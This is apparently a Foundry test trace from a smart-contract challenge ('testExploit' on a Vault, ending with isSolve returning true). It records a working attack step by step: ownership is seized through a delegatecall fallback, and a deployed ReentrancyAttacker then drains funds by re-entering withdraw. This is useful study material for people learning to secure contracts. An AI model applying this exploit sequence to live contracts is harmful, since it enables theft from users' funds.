<!--
 * @Author: Mr.Car
 * @Date: 2025-08-05 10:11:46
-->
```Bash
No files changed, compilation skipped

Ran 1 test for test/Vault.t.sol:VaultExploiter
[PASS] testExploit() (gas: 499773)
Traces:
  [519673] VaultExploiter::testExploit()
    ├─ [0] VM::deal(SHA-256: [0x0000000000000000000000000000000000000002], 1000000000000000000 [1e18])
    │   └─ ← [Return]
    ├─ [0] VM::startPrank(SHA-256: [0x0000000000000000000000000000000000000002])
    │   └─ ← [Return]
    ├─ [0] console::9710a9d0(0000000000000000000000000000000000000000000000000000000000000040000000000000000000000000000000000000000000000000016345785d8a0000000000000000000000000000000000000000000000000000000000000000000ae680bbe9a29de5baa63a00000000000000000000000000000000000000000000) [staticcall]
    │   └─ ← [Revert] unknown selector `0x9710a9d0` for ConsoleCalls
    ├─ [11125] Vault::fallback(0x000000000000000000000000522b3294e6d06aa25ad0f1b8891242e335d3b459, SHA-256: [0x0000000000000000000000000000000000000002])
    │   ├─ [5818] VaultLogic::changeOwner(0x000000000000000000000000522b3294e6d06aa25ad0f1b8891242e335d3b459, SHA-256: [0x0000000000000000000000000000000000000002]) [delegatecall]
    │   │   └─ ← [Stop]
    │   └─ ← [Stop]
    ├─ [22488] Vault::openWithdraw()
    │   └─ ← [Stop]
    ├─ [22560] Vault::deposite{value: 100000000000000000}()
    │   └─ ← [Stop]
    ├─ [332891] → new ReentrancyAttacker@0xE536720791A7DaDBeBdBCD8c8546fb0791a11901
    │   └─ ← [Return] 1329 bytes of code
    ├─ [63831] ReentrancyAttacker::attack{value: 100000000000000000}()
    │   ├─ [22560] Vault::deposite{value: 100000000000000000}()
    │   │   └─ ← [Stop]
    │   ├─ [26163] Vault::withdraw()
    │   │   ├─ [18174] ReentrancyAttacker::receive{value: 100000000000000000}()
    │   │   │   ├─ [17285] Vault::withdraw()
    │   │   │   │   ├─ [9296] ReentrancyAttacker::receive{value: 100000000000000000}()
    │   │   │   │   │   ├─ [8407] Vault::withdraw()
    │   │   │   │   │   │   ├─ [418] ReentrancyAttacker::receive{value: 100000000000000000}()
    │   │   │   │   │   │   │   └─ ← [Stop]
    │   │   │   │   │   │   └─ ← [Stop]
    │   │   │   │   │   └─ ← [Stop]
    │   │   │   │   └─ ← [Stop]
    │   │   │   └─ ← [Stop]
    │   │   └─ ← [Stop]
    │   ├─ [60] PRECOMPILES::sha256{value: 300000000000000000}(0x)
    │   │   └─ ← [Return] 0xe3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
    │   └─ ← [Stop]
    ├─ [461] Vault::isSolve() [staticcall]
    │   └─ ← [Return] true
    ├─ [0] VM::stopPrank()
    │   └─ ← [Return]
    └─ ← [Stop]

Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 838.99µs (253.71µs CPU time)

Ran 1 test suite in 1.49s (838.99µs CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```